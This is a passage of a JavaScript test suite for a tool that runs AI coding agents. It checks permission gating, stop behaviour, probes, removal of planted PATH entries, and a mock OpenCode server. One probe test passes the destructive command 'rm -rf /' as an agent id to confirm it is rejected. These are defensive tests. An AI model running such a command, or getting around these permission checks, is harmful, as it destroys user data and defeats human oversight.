    const reject = waiting.permissions[0].options.find((o) => o.kind === "reject_once").optionId
    runs.answerPermission(id, waiting.permissions[0].requestId, reject)
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(view.message, "Stopped: Fake Agent said nothing for 300 ms.", "the run waited for the time limit instead")
    assert.equal(view.toolCalls.find((call) => call.title === "Run npm test")?.status, "failed")
  } finally {
    await runs.close()
  }
})

await check("Stop after the agent's turn ended, while the checkpoint saves, says there is nothing to stop (review m1)", async () => {
  const runs = registry()
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "page.tsx", content: "<h1>Saved</h1>\n" }) })
    const answers = []
    const unsubscribe = runs.subscribe((view) => {
      if (view.id === id && view.checkpoint?.status === "saving" && answers.length === 0) answers.push(runs.stop(id))
    })
    const view = await settled(runs, id)
    unsubscribe()
    assert.deepEqual(answers, [false], "Stop said yes, and the run still ended Done with its agent kept warm")
    assert.equal(view.state, "done")
    assert.equal(view.checkpoint.status, "ready")
  } finally {
    await runs.close()
  }
})

/** The fake agent's answers to permissions it asked after its turn ended. */
async function lateAnswers(log, count = 1) {
  const deadline = Date.now() + WAIT_MS
  for (;;) {
    const lines = fs.existsSync(log) ? fs.readFileSync(log, "utf8").split("\n").filter(Boolean).map((line) => JSON.parse(line)) : []
    const answers = lines.filter((line) => "lateAnswer" in line).map((line) => line.lateAnswer)
    if (answers.length >= count) return answers
    if (Date.now() > deadline) throw new Error("the fake agent never got an answer to its late permission")
    await new Promise((resolve) => setTimeout(resolve, 25))
  }
}

await check("a permission asked after the turn ended is refused under every policy, never auto-approved (security M4)", async () => {
  for (const permission of ["all", "edits"]) {
    const log = path.join(tmp, `late-${permission}.log`)
    const runs = registry({ log })
    const root = repo()
    try {
      const id = runs.start({ projectRoot: root, agentId: "fake", permission, prompt: steps({ write: "page.tsx", content: "<h1>Late</h1>\n" }, { askAfterAnswer: { kind: "edit", path: "page.tsx" } }) })
      const view = await settled(runs, id)
      assert.equal(view.state, "done", view.message)
      const [answer] = await lateAnswers(log)
      assert.deepEqual(answer, { outcome: "cancelled" }, `under ${permission} a permission after the turn was answered ${JSON.stringify(answer)}`)
      assert.equal(view.permissionLog.some((entry) => String(entry.answer).startsWith("auto:")), false, "a late request was logged as approved")
    } finally {
      await runs.close()
    }
  }
})

await check("a permission still being decided when the turn ends is refused, not auto-approved after it (security M4)", async () => {
  const log = path.join(tmp, "late-deciding.log")
  const runs = registry({ log })
  const root = repo()
  try {
    // Asked inside the turn, then the turn ends at once: under edits the
    // decision waits on git's ignore check, and the answer comes after.
    const id = runs.start({ projectRoot: root, agentId: "fake", permission: "edits", prompt: steps({ write: "page.tsx", content: "<h1>Late</h1>\n" }, { askNoWait: { kind: "edit", path: "page.tsx" } }) })
    const view = await settled(runs, id)
    assert.equal(view.state, "done", view.message)
    const [answer] = await lateAnswers(log)
    assert.deepEqual(answer, { outcome: "cancelled" }, `a permission decided after the turn was answered ${JSON.stringify(answer)}`)
  } finally {
    await runs.close()
  }
})

await check("a late permission under ask never reopens the run, so Stop while the checkpoint saves still says no (security M4)", async () => {
  const log = path.join(tmp, "late-ask.log")
  const runs = registry({ log })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", permission: "ask", prompt: steps({ write: "page.tsx", content: "<h1>Late</h1>\n" }, { askAfterAnswer: { kind: "execute" } }) })
    const states = []
    const answers = []
    const unsubscribe = runs.subscribe((view) => {
      if (view.id !== id) return
      states.push(view.state)
      if (view.checkpoint?.status === "saving" || view.state === "permission") answers.push(runs.stop(id))
    })
    const view = await settled(runs, id)
    unsubscribe()
    await lateAnswers(log)
    assert.equal(states.includes("permission"), false, `the run went back to asking after its turn: ${states.join(" > ")}`)
    assert.ok(answers.length > 0 && answers.every((answer) => answer === false), `Stop said ${JSON.stringify(answers)} for a run that ends Done`)
    assert.equal(view.state, "done")
    assert.equal(view.checkpoint.status, "ready")
  } finally {
    await runs.close()
  }
})

await check("a mid-run switch to accept-edits under edits stops the run; under all it does not", async () => {
  const runs = registry({ mode: "modes" })
  const root = repo()
  try {
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "switching" }, { mode: "accept-edits" }, { sleep: 15_000 }) })
    const view = await settled(runs, id)
    assert.equal(view.state, "stopped")
    assert.equal(view.message, "Stopped: Fake Agent switched to a mode that makes changes without asking.")
    const all = runs.start({ projectRoot: root, agentId: "fake", permission: "all", prompt: steps({ mode: "accept-edits" }, { say: "fine" }) })
    const allowed = await settled(runs, all)
    assert.equal(allowed.state, "done", "under all, the person chose an agent that does not ask")
  } finally {
    await runs.close()
  }
})

await check("a plan of 10 000 entries keeps 50, each cut to 500 characters", async () => {
  const runs = registry()
  const root = repo()
  try {
    const plan = Array.from({ length: 10_000 }, (_, index) => ({ content: `${index} ${"x".repeat(600)}`, priority: "low", status: "pending" }))
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ plan }, { say: "ok" }) })
    const view = await settled(runs, id)
    assert.equal(view.plan.length, 50)
    assert.ok(view.plan.every((entry) => entry.content.length <= 500))
    assert.ok(view.plan[0].content.startsWith("0 "))
  } finally {
    await runs.close()
  }
})

await check("a done run carries its repository, branch, line counts and proof from the checkpoint", async () => {
  const runs = registry()
  const root = repo()
  try {
    fs.writeFileSync(path.join(root, "card.tsx"), '<div className="p-4 text-sm">\n  <p>Price</p>\n</div>\n')
    git(root, "add", "-A")
    git(root, "commit", "-q", "-m", "card")
    const id = runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ write: "card.tsx", content: '<div className="p-6 text-sm">\n  <p>Price</p>\n</div>\n' }, { write: "extra.tsx", content: "a\nb\n" }, { say: "I made the card roomier." }) })
    const view = await settled(runs, id)
    assert.equal(view.state, "done", view.message)
    assert.deepEqual(view.repo, { name: path.basename(root), branch: "main" })
    assert.deepEqual(view.lines, { added: 3, removed: 1 })
    assert.deepEqual(view.proof, {
      lines: [
        { path: "card.tsx", line: 1, old: "p-4", new: "p-6" },
        { path: "extra.tsx", change: "created", lines: 2 },
      ],
      moreLines: 0,
      moreFiles: 0,
    })
    assert.equal((await runs.undo(id)).ok, true, "Undo after Done still works")
    assert.match(read(root, "card.tsx"), /p-4/)
    // Detached HEAD: the short commit id names where the agent worked.
    git(root, "checkout", "-q", "--detach")
    const sha = git(root, "rev-parse", "--short", "HEAD").trim()
    const second = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "nothing" }) }))
    assert.deepEqual(second.repo, { name: path.basename(root), branch: sha })
    assert.deepEqual(second.lines, { added: 0, removed: 0 })
  } finally {
    await runs.close()
  }
})

await check("a folder without git has no repository line", async () => {
  const runs = registry()
  const root = fs.mkdtempSync(path.join(tmp, "plain-"))
  try {
    const view = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "hi" }) }))
    assert.equal(view.state, "done", view.message)
    assert.equal(view.repo, null)
    assert.equal(view.lines, null)
    assert.equal(view.proof, null)
  } finally {
    await runs.close()
  }
})

await check("a follow-up reuses the warm session: resume asks its own prompt in the session that asked, and the cold prompt anywhere else (D8)", async () => {
  const runs = registry()
  const root = repo()
  try {
    const asked = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "first brief" }))
    assert.equal(asked.state, "done", asked.message)
    assert.equal(asked.resumed, false)
    const resume = { sessionId: asked.sessionId, runId: asked.id, prompt: "only the answer" }
    const warm = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "brief plus answer", resume }))
    assert.equal(warm.state, "done", warm.message)
    assert.equal(warm.sessionId, asked.sessionId, "the same agent session")
    assert.equal(warm.agentPid, asked.agentPid, "the same agent process")
    assert.equal(warm.resumed, true)
    assert.equal(warm.text, "ok: only the answer", "the warm session is asked only the answer")
    // A session that is not the one that asked gets the whole brief.
    // A resume that names a run that was not the session's last turn.
    const cold = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "brief plus answer", resume }))
    assert.notEqual(cold.sessionId, asked.sessionId)
    assert.equal(cold.resumed, false)
    assert.equal(cold.text, "ok: brief plus answer")
    assert.throws(() => runs.start({ projectRoot: root, agentId: "fake", prompt: "x", resume: { sessionId: "", runId: "r", prompt: "y" } }), /resume must be/)
    assert.throws(() => runs.start({ projectRoot: root, agentId: "fake", prompt: "x", resume: { sessionId: "s", prompt: "y" } }), /resume must be/, "a resume names the run that asked")
  } finally {
    await runs.close()
  }
})

await check("a follow-up after another change's turn in the same warm session gets a new session and the cold prompt (D8)", async () => {
  const runs = registry()
  const root = repo()
  try {
    const asked = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "first brief" }))
    const between = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "another change" }))
    assert.notEqual(between.sessionId, asked.sessionId, "the other change got its own session")
    const next = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "brief plus answer", resume: { sessionId: asked.sessionId, runId: asked.id, prompt: "only the answer" } }))
    assert.equal(next.agentPid, asked.agentPid, "the same warm process")
    assert.notEqual(next.sessionId, asked.sessionId, "but not the session that asked: it is no longer the warm one")
    assert.notEqual(next.sessionId, between.sessionId)
    assert.equal(next.resumed, false)
    assert.equal(next.text, "ok: brief plus answer")
  } finally {
    await runs.close()
  }
})

await check("a follow-up whose agent quit starts a new process and asks the cold prompt, even when the new session reuses the old id (D8)", async () => {
  const runs = registry({ idleMs: 50 })
  const root = repo()
  try {
    const asked = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "first brief" }))
    await untilDead(asked.agentPid)
    const next = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "brief plus answer", resume: { sessionId: asked.sessionId, runId: asked.id, prompt: "only the answer" } }))
    assert.notEqual(next.agentPid, asked.agentPid)
    assert.equal(next.sessionId, asked.sessionId, "the fake agent numbers sessions per process, so the id comes back")
    assert.equal(next.resumed, false, "a session opened for this run is not the one that asked")
    assert.equal(next.text, "ok: brief plus answer")
  } finally {
    await runs.close()
  }
})

await check("lastWords is what the agent said after its last tool call, never before it (D8)", async () => {
  const runs = registry()
  const root = repo()
  try {
    const spoke = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "Question: Before the edit?" }, { write: "page.tsx", content: "<h1>Bye</h1>\n" }, { say: "Changed the title." }) }))
    assert.equal(spoke.lastWords, "Changed the title.")
    const silent = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "Question: Before the edit?" }, { write: "page.tsx", content: "<h1>Hi</h1>\n" }) }))
    assert.equal(silent.lastWords, "", "a turn that ends on a tool call said nothing after it")
    assert.ok(silent.text.includes("Question: Before the edit?"), "the log keeps every word")
  } finally {
    await runs.close()
  }
})

// ── The check behind Connect (probe) ──────────────────────────────────────

/*
 * A probe makes its folder under os.tmpdir(), which reads TMPDIR on every
 * call: pointing it at a folder of this suite's own lets a case see exactly
 * the folders its probes made, whatever other suites do beside it.
 */
const probeTmp = path.join(tmp, "probe-tmp")
fs.mkdirSync(probeTmp)
const previousTmpdir = process.env.TMPDIR
process.env.TMPDIR = probeTmp
const checkFolders = () => fs.readdirSync(probeTmp).filter((name) => name.startsWith("dezzi-check-"))
const methodsIn = (file) => (fs.existsSync(file) ? logLines(file).map((entry) => entry.method).filter(Boolean) : [])

function cwdOf(pid) {
  try {
    return execFileSync("lsof", ["-a", "-p", String(pid), "-d", "cwd", "-Fn"], { encoding: "utf8" }).split("\n").find((line) => line.startsWith("n"))?.slice(1) ?? null
  } catch {
    return null
  }
}

/** A table row whose fake agent starts in `mode`, whatever the registry's env says. */
function modeAgent(id, name, mode) {
  const file = path.join(tmp, `agent-${id}.sh`)
  fs.writeFileSync(file, `#!/bin/sh\nFAKE_ACP_MODE=${mode} exec ${JSON.stringify(process.execPath)} ${JSON.stringify(FAKE)}\n`)
  fs.chmodSync(file, 0o755)
  return { id, name, command: file, args: [] }
}

await check("probe: the agent starts, answers initialize and is stopped; no session is opened and no prompt is sent", async () => {
  const log = path.join(tmp, "probe-ok.log")
  const runs = registry({ log })
  try {
    const answer = await runs.probe("fake")
    assert.deepEqual(answer, { ok: true, agentInfo: { name: "fake-acp-agent", version: "0.0.1" } })
    assert.deepEqual(methodsIn(log), ["initialize"], "anything past initialize reached the agent")
    assert.deepEqual(runs.pids(), [], "the probe's process outlived its answer")
    assert.deepEqual(checkFolders(), [], "the probe's folder outlived its answer")
  } finally {
    await runs.close()
  }
})

await check("probe: it runs in a new empty private temporary folder, its pid is listed while it lives, and a timeout says the seconds", async () => {
  const runs = registry({ mode: "silent" })
  try {
    const answer = runs.probe("fake", { timeoutMs: 2_000 })
    const pid = await new Promise((resolve, reject) => {
      const deadline = Date.now() + WAIT_MS
      const look = () => {
        const [found] = runs.pids()
        if (found) resolve(found)
        else if (Date.now() > deadline) reject(new Error("no probe pid"))
        else setTimeout(look, 20)
      }
      look()
    })
    const folders = checkFolders()
    assert.equal(folders.length, 1)
    const folder = path.join(probeTmp, folders[0])
    assert.deepEqual(fs.readdirSync(folder), [], "the folder is empty")
    assert.equal(fs.statSync(folder).mode & 0o777, 0o700, "the folder is private")
    const cwd = cwdOf(pid)
    if (cwd !== null) assert.equal(fs.realpathSync(cwd), fs.realpathSync(folder), "the agent did not start in the probe's folder")
    const result = await answer
    assert.equal(result.ok, false)
    assert.equal(result.reason, "timeout")
    assert.equal(result.message, "Fake Agent did not answer in 2 seconds.")
    await untilDead(pid)
    assert.deepEqual(checkFolders(), [])
    assert.deepEqual(runs.pids(), [])
  } finally {
    await runs.close()
  }
})

await check("probe: an agent that quits at once, and one that speaks another protocol version, answer the start sentences", async () => {
  const runs = createAgentRuns({ agents: [modeAgent("quits", "Quitter", "exit-on-start"), modeAgent("v2", "Newer", "v2")], env: process.env, killGraceMs: 500 })
  try {
    const quits = await runs.probe("quits")
    assert.equal(quits.reason, "exited")
    assert.match(quits.message, /^Quitter quit before it could start\. Run .+ in a terminal to see why\.$/)
    const v2 = await runs.probe("v2")
    assert.deepEqual({ ok: v2.ok, reason: v2.reason, message: v2.message }, { ok: false, reason: "protocol", message: "Newer speaks a different version of the agent protocol than Dezzi." })
    assert.deepEqual(checkFolders(), [])
    assert.deepEqual(runs.pids(), [])
  } finally {
    await runs.close()
  }
})

await check("probe: an agent that is not installed or not known starts nothing", async () => {
  const runs = createAgentRuns({ agents: [{ id: "gone", name: "Gone", command: "gone-acp", installed: false }], env: process.env })
  try {
    assert.deepEqual(await runs.probe("gone"), { ok: false, reason: "missing-binary", message: "Gone could not start: gone-acp is not installed on this Mac." })
    assert.equal((await runs.probe("rm -rf /")).reason, "unknown")
    assert.deepEqual(checkFolders(), [])
  } finally {
    await runs.close()
  }
})

await check("probe: two probes of one agent at once share one process", async () => {
  const log = path.join(tmp, "probe-shared.log")
  const runs = registry({ log })
  try {
    const first = runs.probe("fake")
    const second = runs.probe("fake")
    assert.equal(first, second, "the second caller did not get the probe in flight")
    assert.equal((await first).ok, true)
    assert.equal(methodsIn(log).filter((method) => method === "initialize").length, 1)
  } finally {
    await runs.close()
  }
})

await check("probe: at most two run at once; a third waits its turn, then runs", async () => {
  const runs = createAgentRuns({ agents: ["a", "b", "c"].map((id) => modeAgent(id, id.toUpperCase(), "silent")), env: process.env, killGraceMs: 500 })
  const seen = new Set()
  let most = 0
  const watch = setInterval(() => {
    const pids = runs.pids()
    pids.forEach((pid) => seen.add(pid))
    most = Math.max(most, pids.length)
  }, 10)
  try {
    const answers = await Promise.all(["a", "b", "c"].map((id) => runs.probe(id, { timeoutMs: 1_000 })))
    assert.deepEqual(answers.map((answer) => answer.reason), ["timeout", "timeout", "timeout"])
    assert.equal(most, 2, `${most} probes ran at once`)
    assert.equal(seen.size, 3, "the third probe never started its agent")
  } finally {
    clearInterval(watch)
    await runs.close()
  }
})

await check("probe: close() ends a probe in flight, its process and its folder", async () => {
  const runs = registry({ mode: "silent" })
  const answer = runs.probe("fake", { timeoutMs: 10_000 })
  const deadline = Date.now() + WAIT_MS
  while (runs.pids().length === 0) {
    if (Date.now() > deadline) throw new Error("no probe pid")
    await new Promise((resolve) => setTimeout(resolve, 20))
  }
  const [pid] = runs.pids()
  await runs.close()
  const result = await answer
  assert.equal(result.ok, false)
  assert.equal(result.reason, "closed")
  assert.equal(alive(pid), false)
  assert.deepEqual(checkFolders(), [])
  assert.equal((await runs.probe("fake")).reason, "closed", "a closed registry starts no probe")
})

await check("probe: a warm agent and its session are left alone", async () => {
  const log = path.join(tmp, "probe-warm.log")
  const runs = registry({ log })
  const root = repo()
  try {
    const first = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "one" }) }))
    assert.equal(first.state, "done")
    assert.equal((await runs.probe("fake")).ok, true)
    assert.ok(alive(first.agentPid), "the probe ended the warm agent")
    const second = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: steps({ say: "two" }) }))
    assert.equal(second.agentPid, first.agentPid, "the next run did not use the warm agent")
    assert.equal(methodsIn(log).filter((method) => method === "session/new").length, 2, "one session per run, none for the probe")
    assert.equal(methodsIn(log).filter((method) => method === "initialize").length, 2, "the warm agent and the probe, nothing more")
  } finally {
    await runs.close()
  }
})

await check("the PATH an agent starts with drops every entry a project could plant: a run and a probe alike", async () => {
  const shims = path.join(tmp, "planted", "node_modules", ".bin")
  fs.mkdirSync(shims, { recursive: true })
  const seen = path.join(tmp, "agent-path.txt")
  const planted = [shims, "relative/bin", "", ...String(process.env.PATH).split(path.delimiter)].join(path.delimiter)
  const runs = createAgentRuns({ agents: [{ id: "fake", name: "Fake Agent", command: process.execPath, args: [FAKE] }], env: { ...process.env, PATH: planted, FAKE_ACP_MODE: "", FAKE_ACP_PATH_FILE: seen }, killGraceMs: 500 })
  const root = repo()
  const entries = () => fs.readFileSync(seen, "utf8").split(path.delimiter)
  try {
    const run = await settled(runs, runs.start({ projectRoot: root, agentId: "fake", prompt: "x" }))
    assert.equal(run.state, "done", run.message)
    for (const [label, list] of [["run", entries()], ["probe", (fs.rmSync(seen), assert.equal((await runs.probe("fake")).ok, true), entries())]]) {
      assert.ok(!list.includes(shims), `${label}: <project>/node_modules/.bin is on the agent's PATH`)
      assert.ok(!list.some((entry) => entry.split("/").includes("node_modules")), `${label}: a node_modules entry is on the agent's PATH`)
      assert.ok(list.every((entry) => entry && path.isAbsolute(entry)), `${label}: an empty or relative entry is on the agent's PATH: ${list.join(path.delimiter)}`)
      assert.ok(list.length > 0)
    }
    assert.deepEqual(agentEnv({ Path: ["C:/x/node_modules/.bin", "/usr/bin", "."].join(path.delimiter) }).Path, "/usr/bin", "Path is filtered too")
  } finally {
    await runs.close()
  }
})

await check("probe: close({ immediate: true }) leaves no process and no check folder", async () => {
  const runs = registry({ mode: "silent" })
  const answer = runs.probe("fake", { timeoutMs: 10_000 })
  const deadline = Date.now() + WAIT_MS
  while (runs.pids().length === 0) {
    if (Date.now() > deadline) throw new Error("no probe pid")
    await new Promise((resolve) => setTimeout(resolve, 20))
  }
  const [pid] = runs.pids()
  runs.close({ immediate: true })
  assert.deepEqual(checkFolders(), [], "the folder outlived an immediate close")
  await untilDead(pid)
  assert.equal((await answer).ok, false)
  assert.deepEqual(checkFolders(), [])
})

await check("probe: an agent that ignores SIGTERM is ended within the kill grace", async () => {
  const runs = registry({ mode: "ignore-term", killGraceMs: 500 })
  const pids = new Set()
  const watch = setInterval(() => runs.pids().forEach((pid) => pids.add(pid)), 5)
  try {
    const began = Date.now()
    const answer = await runs.probe("fake")
    const took = Date.now() - began
    clearInterval(watch)
    assert.equal(answer.ok, true)
    assert.ok(took < 500 + 1_500, `the probe took ${took} ms`)
    assert.ok(pids.size === 1, "the probe's pid was never listed")
    for (const pid of pids) assert.equal(alive(pid), false, "the agent outlived its probe")
    assert.deepEqual(runs.pids(), [])
  } finally {
    clearInterval(watch)
    await runs.close()
  }
})

await check("probe: an agent that needs a sign-in says so, and a check never says it finished a run", async () => {
  const runs = registry({ mode: "auth-init" })
  try {
    const answer = await runs.probe("fake")
    assert.deepEqual({ ok: answer.ok, reason: answer.reason, message: answer.message }, { ok: false, reason: "needs-sign-in", message: "Fake Agent needs you to sign in before it can work here. Sign in to Fake Agent in a terminal, then connect again." })
  } finally {
    await runs.close()
  }
  const agent = { name: "Fake Agent", command: "fake" }
  assert.equal(failureSentence({ reason: "not-ready" }, agent, "check"), "Fake Agent could not start.")
  assert.equal(failureSentence({ reason: "not-ready" }, agent, "start"), "Fake Agent could not finish the run.", "a run's sentence changed")
  assert.equal(failureSentence({ reason: "needs-sign-in" }, agent, "start"), "Fake Agent could not finish the run.", "a run's sentence changed")
  assert.equal(failureSentence({ reason: "exited" }, agent, "check"), "Fake Agent quit before it could start. Run fake in a terminal to see why.")
})

await check("workspaceRoot runs the session in the chosen project, isolates warm sessions, and propagates sessionUrl", async () => {
  const parent = repo()
  const appDir = path.join(parent, "app")
  fs.mkdirSync(appDir, { recursive: true })
  fs.writeFileSync(path.join(appDir, "page.tsx"), "<h1>Hi</h1>\n")
  const log = path.join(tmp, "workspace-root.jsonl")
  const resolved = []
  const runs = registry({
    log,
    resolveSessionUrl: async ({ agentId, sessionId, cwd }) => {
      resolved.push({ agentId, sessionId, cwd })
      return `http://localhost:4096/${Buffer.from(cwd, "utf8").toString("base64url")}/session/${sessionId}`
    },
  })
  try {
    // First run in parent workspace root (monorepo): edits app/page.tsx, resolves sessionUrl.
    const firstId = runs.start({
      projectRoot: appDir,
      workspaceRoot: parent,
      agentId: "fake",
      prompt: steps({ askThenWrite: "app/page.tsx", content: "<h1>Workspace</h1>\n" }, { say: "Updated." }),
    })
    const first = await settled(runs, firstId)
    assert.equal(first.state, "done")
    assert.equal(fs.readFileSync(path.join(appDir, "page.tsx"), "utf8"), "<h1>Workspace</h1>\n")
    assert.equal(first.workspaceRoot, parent)
    assert.equal(first.checkpointRoot, parent)
    assert.equal(first.sessionUrl, `http://localhost:4096/${Buffer.from(parent, "utf8").toString("base64url")}/session/${first.sessionId}`)
    assert.equal(resolved[0].cwd, parent)

    // Undo restores app/page.tsx cleanly while authorizing against appDir (projectRoot).
    const undone = await runs.undo(firstId, { projectRoot: appDir })
    assert.equal(undone.ok, true, undone.message)
    assert.equal(fs.readFileSync(path.join(appDir, "page.tsx"), "utf8"), "<h1>Hi</h1>\n")

    // Second run on appDir itself with continueSession: true must NOT reuse parent's warm session.
    const secondId = runs.start({
      projectRoot: appDir,
      workspaceRoot: appDir,
      agentId: "fake",
      continueSession: true,
      prompt: steps({ say: "App only." }),
    })
    const second = await settled(runs, secondId)
    assert.equal(second.state, "done")
    assert.equal(second.resumed, false, "switching workspaceRoot must open a fresh session in the new folder")
    const opened = logLines(log).filter((line) => line.method === "session/new")
    assert.deepEqual(opened.map((line) => line.params.cwd), [parent, appDir])
  } finally {
    await runs.close()
  }
})

// ── Direct OpenCode-compatible server execution (HTTP + Unix socket) and errorCode classification ──

function readJsonBody(req) {
  return new Promise((resolve) => {
    const chunks = []
    req.on("data", (chunk) => chunks.push(chunk))
    req.on("end", () => {
      const raw = Buffer.concat(chunks).toString("utf8")
      if (!raw.trim()) return resolve({})
      try {
        resolve(JSON.parse(raw))
      } catch {
        resolve({})
      }
    })
  })
}

async function createMockOpenCodeServer({ socketPath = null, authFailOn = null, onTurn = null } = {}) {
  const requests = []
  const sessions = new Map()
  const patches = []
  const promptCalls = []
  const permissionReplies = []
  const aborts = []
  const pendingPerms = new Map()
  let sessionSeq = 0
  let msgSeq = 0
  let permSeq = 0

  const server = http.createServer(async (req, res) => {
    const parsed = new URL(req.url, "http://127.0.0.1")
    const pathname = parsed.pathname
    const directory = parsed.searchParams.get("directory") ?? ""
    const body = req.method === "POST" || req.method === "PATCH" ? await readJsonBody(req) : null
    requests.push({ method: req.method, pathname, directory, body })

    const send = (status, data) => {
      res.writeHead(status, { "content-type": "application/json" })
      res.end(data === undefined ? "" : JSON.stringify(data))
    }

    if (authFailOn && (authFailOn === pathname || (authFailOn === "session" && pathname === "/session") || (authFailOn === "health" && pathname === "/global/health"))) {
      return send(401, { error: "unauthorized" })
    }

    if (req.method === "GET" && pathname === "/global/health") {
      return send(200, { healthy: true, version: "2.4.0" })
    }

    if (req.method === "GET" && pathname === "/provider") {
      return send(200, {
        connected: ["demo"],
        default: { demo: "fast" },
        all: [
          {
            id: "demo",
            name: "Demo Provider",
            models: {
              fast: { id: "fast", name: "Fast", variants: ["low", "high"] },
              deep: { id: "deep", name: "Deep" },
            },
          },
        ],
      })
    }

    if (req.method === "POST" && pathname === "/session") {
      const id = `oc_sess_${++sessionSeq}`
      sessions.set(id, { id, directory, title: body?.title ?? null, groupID: null, status: "idle", messages: [] })
      return send(200, { id, directory })
    }

    const patchMatch = req.method === "PATCH" && /^\/session\/([^/]+)$/.exec(pathname)
    if (patchMatch) {
      const sid = decodeURIComponent(patchMatch[1])
      const sess = sessions.get(sid)
      if (!sess) return send(404, { error: "not found" })
      sess.groupID = body?.groupID ?? sess.groupID
      patches.push({ sessionId: sid, directory, body })
      return send(200, { id: sid, groupID: sess.groupID })
    }

    if (req.method === "GET" && pathname === "/session/status") {
      const out = {}
      for (const [sid, sess] of sessions) out[sid] = { type: sess.status }
      return send(200, out)
    }

    const msgMatch = req.method === "GET" && /^\/session\/([^/]+)\/message$/.exec(pathname)
    if (msgMatch) {
      const sid = decodeURIComponent(msgMatch[1])
      const sess = sessions.get(sid)
      return send(200, sess ? sess.messages : [])
    }

    const promptMatch = req.method === "POST" && /^\/session\/([^/]+)\/prompt_async$/.exec(pathname)
    if (promptMatch) {
      const sid = decodeURIComponent(promptMatch[1])
      const sess = sessions.get(sid)
      if (!sess) return send(404, { error: "not found" })
      promptCalls.push({ sessionId: sid, directory, body })
      sess.status = "busy"
      const turnApi = {
        sessionId: sid,
        session: sess,
        body,
        addMessage(role, parts, { completed = false, error = null } = {}) {
          const msg = { info: { id: `msg_${++msgSeq}`, role, time: completed ? { completed: Date.now() } : {}, ...(error ? { error } : {}) }, parts }
          sess.messages.push(msg)
          return msg
        },
        askPermission({ permission = "bash", patterns = [], callID = "call_perm_1" } = {}) {
          const id = `oc_perm_${++permSeq}`
          let resolveReply
          const waitReply = new Promise((resolve) => (resolveReply = resolve))
          pendingPerms.set(id, { id, sessionID: sid, permission, patterns, tool: { callID }, resolveReply })
          return waitReply
        },
      }
      Promise.resolve().then(() => onTurn?.(turnApi))
      res.writeHead(204)
      res.end()
      return
    }

    if (req.method === "GET" && pathname === "/permission") {
      const list = [...pendingPerms.values()].map(({ id, sessionID, permission, patterns, tool }) => ({ id, sessionID, permission, patterns, tool }))
      return send(200, list)
    }

    const permReplyMatch = req.method === "POST" && /^\/permission\/([^/]+)\/reply$/.exec(pathname)
    if (permReplyMatch) {
      const pid = decodeURIComponent(permReplyMatch[1])
      const entry = pendingPerms.get(pid)
      if (!entry) return send(404, { error: "not found" })
      pendingPerms.delete(pid)
      permissionReplies.push({ permissionId: pid, sessionId: entry.sessionID, body })
      entry.resolveReply(body?.reply ?? "reject")
      return send(200, { ok: true })
    }

    const abortMatch = req.method === "POST" && /^\/session\/([^/]+)\/abort$/.exec(pathname)
    if (abortMatch) {
      const sid = decodeURIComponent(abortMatch[1])
      aborts.push(sid)
      const sess = sessions.get(sid)
      if (sess) {
        sess.status = "idle"
        sess.messages.push({ info: { id: `msg_${++msgSeq}`, role: "assistant", error: { name: "MessageAbortedError" } }, parts: [] })
      }
      return send(200, { ok: true })
    }

    send(404, { error: "not found" })
  })

  if (socketPath) {
    fs.mkdirSync(path.dirname(socketPath), { recursive: true })
    fs.rmSync(socketPath, { force: true })
    await new Promise((resolve, reject) => {
      server.once("error", reject)
      server.listen(socketPath, resolve)
    })
  } else {
    await new Promise((resolve, reject) => {
      server.once("error", reject)
      server.listen(0, "127.0.0.1", resolve)
    })
  }

  return {
    server,
    socketPath,
    port: socketPath ? null : server.address().port,
    baseUrl: socketPath ? null : `http://127.0.0.1:${server.address().port}`,
    requests,
    sessions,
    patches,
    promptCalls,
    permissionReplies,
    aborts,
    close: () =>
      new Promise((resolve) => {
        server.close(() => {
          if (socketPath) fs.rmSync(socketPath, { force: true })
          resolve()
        })
      }),
  }
}

function makeBlockedScript(name, body) {
  const file = path.join(tmp, name)
  fs.writeFileSync(file, `#!/bin/sh\n${body}\n`)
  fs.chmodSync(file, 0o755)
  return file
}

await check("direct OpenCode-compatible HTTP server execution: groupID, streaming tool calls & text, permissions, Same chat, abort, and immediate sessionUrl even when CLI binary exits SIGKILL", async () => {
  const root = repo()
  const sigkillBin = makeBlockedScript("sigkill-bin.sh", "kill -9 $$")
  let turnIndex = 0
  const mock = await createMockOpenCodeServer({
    onTurn: async ({ session, addMessage, askPermission }) => {
      turnIndex += 1
      if (turnIndex === 1) {
        const msg = addMessage("assistant", [
          { id: "r1", type: "reasoning", text: "Planning edit." },
          { id: "t1", type: "tool", callID: "c1", tool: "edit", state: { status: "running", title: "Editing page.tsx", input: { filePath: path.join(root, "page.tsx") } } },
          { id: "txt1", type: "text", text: "Part 1. " },
        ])
        const reply = await askPermission({ permission: "bash", patterns: [path.join(root, "page.tsx")], callID: "c_bash" })
        fs.writeFileSync(path.join(root, "page.tsx"), "<h1>OpenCode</h1>\n")
        msg.parts[1] = { id: "t1", type: "tool", callID: "c1", tool: "edit", state: { status: "completed", title: "Edited page.tsx", input: { filePath: path.join(root, "page.tsx") } } }
        msg.parts[2] = { id: "txt1", type: "text", text: `Part 1. Approved (${reply}).` }
        msg.info.time = { completed: Date.now() }
        session.status = "idle"
      } else if (turnIndex === 2) {
        addMessage("assistant", [{ id: "txt2", type: "text", text: "Second turn in same chat." }], { completed: true })
        session.status = "idle"
